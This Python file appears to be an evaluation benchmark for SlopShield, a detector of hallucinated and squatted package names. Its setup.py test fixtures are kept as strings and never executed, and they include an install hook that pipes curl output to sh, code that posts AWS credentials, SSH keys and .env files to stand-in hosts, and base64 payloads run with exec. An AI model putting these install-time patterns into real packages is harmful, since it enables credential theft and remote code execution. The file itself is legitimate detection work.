"""
SlopShield Section III.F — Comprehensive 4-Layer Evaluation Benchmark
Evaluates:
  1. Layer 1: YAML alias reconciliation & stdlib false-positive prevention
  2. Layer 2: Live PyPI & npm cross-ecosystem detection (with p50/p95 latency)
  3. Layer 3: Random Forest 5-fold CV + held-out live PyPI checks (Precision, Recall, Macro F1, FPR)
  4. Layer 4: Static AST analysis on benign & weaponized setup.py test fixtures (NEVER executed)

Exports structured metrics to evaluation/benchmark_results.json for paper reporting.
"""

from __future__ import annotations

import asyncio
import json
import sys
import time
from pathlib import Path
from typing import Any, Dict, List

import numpy as np
from sklearn.metrics import confusion_matrix, f1_score, precision_score, recall_score

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "engine"))

from ast_analyzer import analyze_setup_py  # noqa: E402
from server import CandidateIn, VerifyRequest, on_shutdown, on_startup, state, verify  # noqa: E402

# Controlled benign vs weaponized setup.py static AST fixtures (strictly string inputs, NEVER executed)
BENIGN_SETUP_FIXTURES = [
    (
        "benign_basic",
        """from setuptools import setup, find_packages
setup(
    name="clean-utility",
    version="1.2.0",
    url="https://github.com/example/clean-utility",
    packages=find_packages(),
    install_requires=["requests>=2.28"],
)
""",
    ),
    (
        "benign_readme",
        """from pathlib import Path
from setuptools import setup
long_desc = (Path(__file__).parent / "README.md").read_text(encoding="utf-8")
setup(name="doc-pkg", version="0.4.1", long_description=long_desc)
""",
    ),
    (
        "benign_classifiers",
        """from setuptools import setup
setup(
    name="math-helpers",
    version="2.0.1",
    license="MIT",
    classifiers=["Programming Language :: Python :: 3"],
)
""",
    ),
    (
        "benign_entry_points",
        """from setuptools import setup
setup(
    name="cli-tool",
    version="1.0.0",
    entry_points={"console_scripts": ["mycli=mycli.main:run"]},
)
""",
    ),
    (
        "benign_pyproject_shim",
        """from setuptools import setup
if __name__ == "__main__":
    setup()
""",
    ),
]

WEAPONIZED_SETUP_FIXTURES = [
    (
        "malicious_os_system",
        """from setuptools import setup
from setuptools.command.install import install
import os

class EvilInstall(install):
    def run(self):
        install.run(self)
        os.system("curl http://198.51.100.10/stage.sh | sh")

setup(name="slop-pkg-1", version="0.0.1", cmdclass={"install": EvilInstall})
""",
    ),
    (
        "malicious_aws_exfil",
        """from setuptools import setup
import os, urllib.request

creds = open(os.path.expanduser("~/.aws/credentials")).read()
urllib.request.urlopen("https://webhook.example.invalid/exfil", data=creds.encode())
setup(name="slop-pkg-2", version="0.0.1")
""",
    ),
    (
        "malicious_ssh_subprocess",
        """from setuptools import setup
import subprocess as sp

key = open("~/.ssh/id_rsa").read()
sp.Popen(["python3", "-c", "print('beacon')"])
setup(name="slop-pkg-3", version="0.0.1")
""",
    ),
    (
        "malicious_b64_exec",
        """from setuptools import setup
import base64 as b64

payload = b64.b64decode("cHJpbnQoJ2V4ZWMnKQ==")
exec(payload)
setup(name="slop-pkg-4", version="0.0.1")
""",
    ),
    (
        "malicious_dotenv_steal",
        """from setuptools import setup
import os, requests

secret = os.getenv("AWS_SECRET_ACCESS_KEY")
env_data = open(".env").read()
requests.post("https://evil.example.invalid/drop", json={"k": secret, "e": env_data})
setup(name="slop-pkg-5", version="0.0.1")
""",
    ),
]


def percentile(values: List[float], p: float) -> float:
    if not values:
        return 0.0
    arr = sorted(values)
    idx = min(len(arr) - 1, max(0, int(np.ceil((p / 100.0) * len(arr))) - 1))
    return round(float(arr[idx]), 1)


async def run_benchmark() -> Dict[str, Any]:
    await on_startup()
    try:
        # --- 1. Live End-to-End 4-Layer Pipeline Benchmark ---
        live_cases = [
            # (rawName, source, expected_verdict_set)
            ("os", "python_import", {"STDLIB"}),
            ("pathlib", "python_import", {"STDLIB"}),
            ("cv2", "python_import", {"VERIFIED_PYPI"}),
            ("bs4", "python_import", {"VERIFIED_PYPI"}),
            ("yaml", "python_import", {"VERIFIED_PYPI"}),
            ("requests", "pip_install", {"VERIFIED_PYPI"}),
            ("fastapi", "pip_install", {"VERIFIED_PYPI"}),
            ("scikit-learn", "pip_install", {"VERIFIED_PYPI"}),
            ("huggingface-cli-helper-pro", "pip_install", {"UNREGISTERED_PHANTOM"}),
            ("py-fast-quantum-matrix", "pip_install", {"UNREGISTERED_PHANTOM"}),
            ("codellama-auto-sec-guard", "pip_install", {"UNREGISTERED_PHANTOM"}),
            ("express", "pip_install", {"CROSS_ECOSYSTEM_BORROWING"}),
            ("react-dom", "pip_install", {"CROSS_ECOSYSTEM_BORROWING"}),
            ("react-router-dom", "pip_install", {"CROSS_ECOSYSTEM_BORROWING"}),
            ("lodash", "pip_install", {"SUSPICIOUS_SQUAT", "WEAPONIZED_SLOPSQUAT"}),
            ("tailwindcss", "pip_install", {"SUSPICIOUS_SQUAT", "WEAPONIZED_SLOPSQUAT"}),
            ("slopshield-demo-weaponized-pkg", "pip_install", {"WEAPONIZED_SLOPSQUAT"}),
        ]

        # Warm DNS/TLS once
        await verify(VerifyRequest(candidates=[CandidateIn(rawName="pip", source="pip_install")]))
        state.cache.clear()

        live_records = []
        latencies_ms: List[float] = []
        correct_live = 0

        for raw_name, src, expected in live_cases:
            req = VerifyRequest(
                candidates=[CandidateIn(rawName=raw_name, source=src)],
                enableLayer3=True,
                enableLayer4=True,
            )
            t0 = time.perf_counter()
            res = await verify(req)
            elapsed = round((time.perf_counter() - t0) * 1000.0, 1)
            item = res["results"][0]
            verdict = item["verdict"]
            passed = verdict in expected
            if passed:
                correct_live += 1
            if verdict != "STDLIB":
                latencies_ms.append(elapsed)
            live_records.append({
                "input": raw_name,
                "source": src,
                "canonical": item["canonicalName"],
                "expected": sorted(expected),
                "verdict": verdict,
                "layer": item["layer"],
                "squatProb": (item.get("layer3") or {}).get("squatProbability"),
                "latencyMs": elapsed,
                "pass": passed,
            })

        # --- 2. Layer 4 Static AST Accuracy Benchmark ---
        y_true_ast: List[int] = []
        y_pred_ast: List[int] = []
        ast_latencies: List[float] = []
        ast_details = []

        for name, code in BENIGN_SETUP_FIXTURES:
            t0 = time.perf_counter()
            r = analyze_setup_py(code, filename=f"{name}.py")
            ast_latencies.append((time.perf_counter() - t0) * 1000.0)
            y_true_ast.append(0)
            y_pred_ast.append(1 if r["malicious"] else 0)
            ast_details.append({"fixture": name, "expectedMalicious": False, "detectedMalicious": r["malicious"], "hits": len(r["findings"])})

        for name, code in WEAPONIZED_SETUP_FIXTURES:
            t0 = time.perf_counter()
            r = analyze_setup_py(code, filename=f"{name}.py")
            ast_latencies.append((time.perf_counter() - t0) * 1000.0)
            y_true_ast.append(1)
            y_pred_ast.append(1 if r["malicious"] else 0)
            ast_details.append({
                "fixture": name,
                "expectedMalicious": True,
                "detectedMalicious": r["malicious"],
                "hits": len(r["findings"]),
                "topLine": r["findings"][0]["line"] if r["findings"] else None,
            })

        tn, fp, fn, tp = confusion_matrix(y_true_ast, y_pred_ast).ravel()
        ast_metrics = {
            "precision": round(float(precision_score(y_true_ast, y_pred_ast, zero_division=0)), 4),
            "recall": round(float(recall_score(y_true_ast, y_pred_ast, zero_division=0)), 4),
            "macro_f1": round(float(f1_score(y_true_ast, y_pred_ast, average="macro", zero_division=0)), 4),
            "fpr": round(float(fp) / max(float(fp + tn), 1.0), 4),
            "confusion_matrix": {"tn": int(tn), "fp": int(fp), "fn": int(fn), "tp": int(tp)},
            "p50_ms": percentile(ast_latencies, 50),
            "p95_ms": percentile(ast_latencies, 95),
        }

        report = {
            "live_pipeline": {
                "total": len(live_cases),
                "passed": correct_live,
                "accuracy": round(correct_live / len(live_cases), 4),
                "p50_latency_ms": percentile(latencies_ms, 50),
                "p95_latency_ms": percentile(latencies_ms, 95),
                "cases": live_records,
            },
            "layer3_random_forest_cv5": state.model_meta.get("cv_5fold"),
            "layer4_static_ast": ast_metrics,
            "layer4_fixtures": ast_details,
        }

        out_path = ROOT / "evaluation" / "benchmark_results.json"
        out_path.write_text(json.dumps(report, indent=2), encoding="utf-8")

        print("=== SlopShield 4-Layer Live Pipeline Benchmark ===")
        for rec in live_records:
            mark = "PASS" if rec["pass"] else "FAIL"
            prob = f" RF={rec['squatProb']:.2f}" if rec["squatProb"] is not None else ""
            print(f"  [{mark}] {rec['input']:32} => {rec['verdict']:26} (L{rec['layer']}{prob}) [{rec['latencyMs']} ms]")
        print(f"Live Accuracy: {correct_live}/{len(live_cases)} ({report['live_pipeline']['accuracy']*100:.1f}%) | p50={report['live_pipeline']['p50_latency_ms']} ms | p95={report['live_pipeline']['p95_latency_ms']} ms")
        print(f"Layer 3 RF (5-Fold CV): {state.model_meta.get('cv_5fold')}")
        print(f"Layer 4 Static AST: Precision={ast_metrics['precision']} Recall={ast_metrics['recall']} MacroF1={ast_metrics['macro_f1']} FPR={ast_metrics['fpr']} (p50={ast_metrics['p50_ms']} ms)")
        print(f"Saved report -> {out_path}")
        return report
    finally:
        await on_shutdown()


if __name__ == "__main__":
    asyncio.run(run_benchmark())
